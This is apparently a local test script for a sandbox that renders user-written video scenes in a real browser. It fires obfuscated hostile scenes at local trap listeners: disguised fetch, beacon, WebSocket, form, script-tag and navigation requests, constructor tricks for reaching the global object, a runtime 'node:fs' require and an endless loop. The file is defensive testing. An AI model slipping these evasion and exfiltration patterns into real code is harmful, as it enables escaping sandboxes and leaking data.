// Real-browser test of the scene checker (task 50), LOCAL only. It bundles the video package, then runs the checker on a good scene and on
// scenes that try to misbehave. Two listeners (this machine's loopback and its LAN address) prove that nothing a scene does can leave the
// page: loopback is stopped by the page policy, the LAN address by the browser's dead proxy (the jail).
//
//   node exporter/test/check-scene.local.mjs
import { createServer } from "node:http";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { createRequire } from "node:module";

const here = dirname(fileURLToPath(import.meta.url));
const root = resolve(here, "..", "..");
const requireRoot = createRequire(join(root, "package.json"));
const { bundle } = requireRoot("@remotion/bundler");
const { checkScene, compileScene, drawScene } = await import("../src/check-scene.mjs");

let passed = 0;
let failed = 0;
const check = (name, ok, detail = "") => {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${ok || !detail ? "" : `  (${String(detail).slice(0, 400)})`}`);
  if (ok) passed += 1;
  else failed += 1;
};

// Anything that reaches the port is a leak. It is reached two ways: by the loopback ADDRESS (Chrome never proxies loopback, so only the
// page policy can stop that) and by the NAME trap.test, which the browser is told to resolve to this machine (--host-resolver-rules).
// Chrome sends a host name through the proxy, so the jail must stop the name. A control run without the jail shows the name does arrive.
const hits = [];
const server = createServer((request, response) => {
  hits.push(`${request.headers.host} ${request.method} ${request.url}`);
  response.writeHead(200, { "access-control-allow-origin": "*" });
  response.end("ok");
});
await new Promise((done) => server.listen(0, "127.0.0.1", done));
const port = server.address().port;
const loopTrap = `http://127.0.0.1:${port}`;
const nameTrap = `http://trap.test:${port}`;
const mapNames = { chromiumOptions: { flags: { "host-resolver-rules": "MAP trap.test 127.0.0.1" } } };
console.log(`traps: ${loopTrap} and ${nameTrap}`);
const serveUrl = await bundle({ entryPoint: join(root, "video", "src", "entry.ts"), publicDir: join(root, "video", "public") });
const facts = { name: "Glioma", value: 99.08, rows: [{ label: "A", value: 96.06 }] };
const options = { serveUrl, facts, frames: 150, browser: mapNames };

const GOOD = `import React from "react";
import { Bars, BigNumber, Heading, Panel, Screen, Split, Stack, Tag } from "../../../src/kit";
export const Scene = ({ data }: { data: { name: string; value: number; rows: { label: string; value: number }[] } }) => (
  <Screen kicker="Check">
    <Split weights={[1, 1.4]} space={48}>
      <Stack justify="center" space={24}>
        <Tag>MODULE ANSWER</Tag>
        <Heading size="display" at={0.2}>{data.name}</Heading>
        <BigNumber value={data.value} decimals={2} suffix="%" at={0.4} size={140} />
      </Stack>
      <Stack justify="center">
        <Panel title="TEST ACCURACY" at={0.3} style={{ minHeight: 520 }}>
          <Bars rows={data.rows.map((row) => ({ label: row.label, value: row.value, text: row.value.toFixed(2) + "%" }))} at={0.8} gap={0.2} />
        </Panel>
      </Stack>
    </Split>
  </Screen>
);
`;
// A hostile scene is the good scene plus a function that runs while it draws.
const withBody = (body) => GOOD.replace("export const Scene =", `const sneak = () => { ${body} };\nexport const Scene =`).replace('<Screen kicker="Check">', '<Screen kicker="Check">{(sneak(), null)}');

// ---- a good scene ------------------------------------------------------------------------------------------------------------------
const good = await checkScene({ ...options, code: GOOD });
check("A scene that follows the rules passes the read, the compile and the drawing", good.ok, good.problems.join(" | "));
check("It gives back the compiled code", typeof good.js === "string" && good.js.includes("exports"));

// ---- refused by reading the text -----------------------------------------------------------------------------------------------------
for (const [name, code] of [
  ["fetch", `${GOOD}\nconst leak = () => fetch("${loopTrap}/fetch");`],
  ["eval", `${GOOD}\nconst leak = () => eval("1");`],
  ["document access", `${GOOD}\nconst leak = () => document.cookie;`],
  ["a dynamic import", `${GOOD}\nconst leak = () => import("${loopTrap}/m.js");`],
  ["an import of another package", `import fs from "node:fs";\n${GOOD}`],
]) {
  const result = await checkScene({ ...options, code, render: false });
  check(`Reading the text refuses ${name}`, !result.ok && result.stage === "read", result.problems.join(" | "));
}
const typo = await checkScene({ ...options, code: GOOD.replace('<Heading size="display" at={0.2}>{data.name}</Heading>', '<Heading size="display" at={0.2}>{data.name}'), render: false });
check("A file that does not compile is reported with a line number", !typo.ok && typo.stage === "compile" && /Line \d+/.test(typo.problems.join()), typo.problems.join(" | "));

// ---- code that gets past the text check, drawn in a real browser ------------------------------------------------------------------------
// The text check only reads words. These build the dangerous names at run time, which it cannot see, and they are drawn WITHOUT the text
// check (drawScene), so they really run. Each logs a marker, so a test that never ran cannot pass.
const G = `const g = (function () { return this; })();`;
const targets = [loopTrap, nameTrap];
const sneaky = (mark, bodyFor) => ({ mark, body: `console.log("RAN:${mark}"); ${G} ${targets.map((trap, i) => `try { ${bodyFor(trap, i)} } catch (e) { console.log("BLOCKED:${mark}:" + String(e).slice(0, 60)); }`).join(" ")}` });
const attacks = {
  "fetch": sneaky("fetch", (trap) => `const f = g["fe" + "tch"]; if (f) f("${trap}/fetch").catch(() => {});`),
  "an image request": sneaky("image", (trap) => `const I = g["Im" + "age"]; if (I) { const i = new I(); i.src = "${trap}/image"; }`),
  "a WebSocket": sneaky("websocket", (trap) => `const W = g["Web" + "Socket"]; if (W) new W("${trap.replace("http", "ws")}/ws");`),
  "a form post": sneaky("form", (trap) => `const d = g["docu" + "ment"]; if (d) { const f = d.createElement("form"); f.action = "${trap}/form"; f.method = "post"; d.body.appendChild(f); f.submit(); }`),
  "a sendBeacon": sneaky("beacon", (trap) => `const n = g["navi" + "gator"]; if (n && n.sendBeacon) n.sendBeacon("${trap}/beacon", "x");`),
  "an image tag in the page": sneaky("imgtag", (trap) => `const d = g["docu" + "ment"]; if (d) { const i = d.createElement("img"); i.src = "${trap}/imgtag"; d.body.appendChild(i); }`),
  "a script tag": sneaky("script", (trap) => `const d = g["docu" + "ment"]; if (d) { const s = d.createElement("script"); s.src = "${trap}/script.js"; d.head.appendChild(s); }`),
  "an iframe": sneaky("iframe", (trap) => `const d = g["docu" + "ment"]; if (d) { const f = d.createElement("iframe"); f.src = "${trap}/iframe"; d.body.appendChild(f); }`),
  "a window.open": sneaky("open", (trap) => `const o = g["op" + "en"]; if (o) o.call(g, "${trap}/open");`),
  "navigating the page away": sneaky("navigate", (trap) => `const l = g["loca" + "tion"]; if (l) l.href = "${trap}/navigate";`),
  "a style sheet": sneaky("css", (trap) => `const d = g["docu" + "ment"]; if (d) { const l = d.createElement("link"); l.rel = "stylesheet"; l.href = "${trap}/style.css"; d.head.appendChild(l); }`),
};
// Two layers are proved, one at a time.
//   hardened (the product): strict mode, locked function constructors, shadowed names. The code must not even obtain the global object.
//   unsafe (tests only): the code CAN reach the global object, so only the page policy and the jail stand between it and the network.
// The page policy cannot stop navigating away or opening a window to the loopback ADDRESS (Chrome does not proxy it): those two are
// asserted against the name only, and listed as known. Everything else must not arrive by either route, in either mode.
const KNOWN_FOR_LOOPBACK = new Set(["a window.open", "navigating the page away"]);
for (const unsafe of [false, true]) {
  const mode = unsafe ? "policy only" : "hardened";
  for (const [name, attack] of Object.entries(attacks)) {
    const before = hits.length;
    const compiled = await compileScene(withBody(attack.body));
    const result = compiled.js ? await drawScene({ ...options, js: compiled.js, timeoutMs: 20000, unsafe }) : { ok: false, problems: compiled.problems, logs: [] };
    await new Promise((done) => setTimeout(done, 500));
    const ran = result.logs.some((line) => line.includes(`RAN:${attack.mark}`));
    check(`[${mode}] ${name}: the hostile scene really ran`, ran, `${compiled.problems.join(" | ")} ${result.problems.join(" | ")} logs=${result.logs.slice(0, 3).join(" ; ")}`);
    const arrived = hits.slice(before);
    const byName = arrived.filter((hit) => hit.startsWith("trap.test"));
    const byAddress = arrived.filter((hit) => !hit.startsWith("trap.test"));
    check(`[${mode}] ${name}: nothing reached the network by name`, byName.length === 0, byName.join(" | "));
    if (KNOWN_FOR_LOOPBACK.has(name) && unsafe) console.log(`KNOWN  [${mode}] ${name}: ${byAddress.length ? "reaches the loopback address" : "does not reach the loopback address"} (the cloud checker has no route out, the editor uses a sandboxed iframe)`);
    else check(`[${mode}] ${name}: nothing reached the network by address`, byAddress.length === 0, byAddress.join(" | "));
  }
}
// The global object: reachable in unsafe mode, not in the product's mode, by any of the usual routes.
const globalRoutes = {
  "a plain function's this": `(function () { return this; })()`,
  "the Function constructor through an arrow": `(() => {}).constructor("return this")()`,
  "the Function constructor through an object": `({}).constructor.constructor("return this")()`,
  "the async function constructor": `Object.getPrototypeOf(async function () {}).constructor("return this")()`,
  "the generator function constructor": `Object.getPrototypeOf(function* () {}).constructor("return this")()`,
};
for (const [name, expression] of Object.entries(globalRoutes)) {
  const body = `console.log("RAN:global"); let g = null; try { g = ${expression}; } catch (e) { console.log("BLOCKED:global:" + String(e).slice(0, 80)); } if (g && g.document) console.log("GOT-GLOBAL");`;
  const compiled = await compileScene(withBody(body));
  const hardened = await drawScene({ ...options, js: compiled.js, timeoutMs: 20000 });
  check(`The global object is not reachable by ${name}`, hardened.logs.some((line) => line.includes("RAN:global")) && !hardened.logs.some((line) => line.includes("GOT-GLOBAL")), hardened.logs.slice(0, 4).join(" ; "));
}
{
  const compiled = await compileScene(withBody(`console.log("RAN:global"); const g = (function () { return this; })(); if (g && g.document) console.log("GOT-GLOBAL");`));
  const open = await drawScene({ ...options, js: compiled.js, timeoutMs: 20000, unsafe: true });
  check("Control: in the test-only unsafe mode the global object IS reachable, so the checks above could fail", open.logs.some((line) => line.includes("GOT-GLOBAL")), open.logs.slice(0, 3).join(" ; "));
}
// The scene still works: the lock must not break React, Remotion or the kit.
{
  const good = await checkScene({ ...options, code: GOOD });
  check("A good scene still draws after the function constructors are locked", good.ok, good.problems.join(" | "));
}
// Control: without the jail the same navigation by name DOES arrive, so the test above could fail, and the trap works.
{
  const before = hits.length;
  const compiled = await compileScene(withBody(attacks["navigating the page away"].body));
  await drawScene({ ...options, js: compiled.js, timeoutMs: 20000, jail: false, unsafe: true });
  await new Promise((done) => setTimeout(done, 500));
  check("Control: without the jail, navigating to the name does arrive", hits.slice(before).some((hit) => hit.startsWith("trap.test")), hits.slice(before).join(" | "));
}
// ---- a module the host does not offer, asked for at run time ------------------------------------------------------------------------------
const requireAttack = await compileScene(withBody(`console.log("RAN:require"); const r = (typeof require === "function" ? require : null); if (r) r(["no", "de:fs"].join(""));`));
const requireResult = await drawScene({ ...options, js: requireAttack.js, timeoutMs: 20000 });
check("A module the host does not offer cannot be loaded at run time", !requireResult.ok && requireResult.logs.some((line) => line.includes("RAN:require")), requireResult.problems.join(" | "));

// ---- a scene that never finishes drawing ----------------------------------------------------------------------------------------------
const spinStarted = Date.now();
const spin = await compileScene(withBody(`console.log("RAN:spin"); const end = Date.now() + 600000; while (Date.now() < end) { /* spin */ }`));
const spinResult = await drawScene({ ...options, js: spin.js, timeoutMs: 12000 });
check("A scene that never finishes drawing is stopped and reported", !spinResult.ok && Date.now() - spinStarted < 90000, `${Date.now() - spinStarted} ms, ${spinResult.problems.join(" | ")}`);

// ---- layout problems come back as sentences ------------------------------------------------------------------------------------------
const crowded = await checkScene({ ...options, code: GOOD.replace('size={140}', 'size={140} style={{ position: "absolute", left: 1500, top: 700 }}').replace("minHeight: 520", "minHeight: 1400") });
check("A scene whose parts leave the stage is told exactly what and where", !crowded.ok && crowded.stage === "render" && /px (past|below|above)|overlaps|spills/.test(crowded.problems.join()), crowded.problems.join(" | "));

server.close();
console.log(`\n${passed} of ${passed + failed} checks passed.`);
process.exit(failed ? 1 : 0);
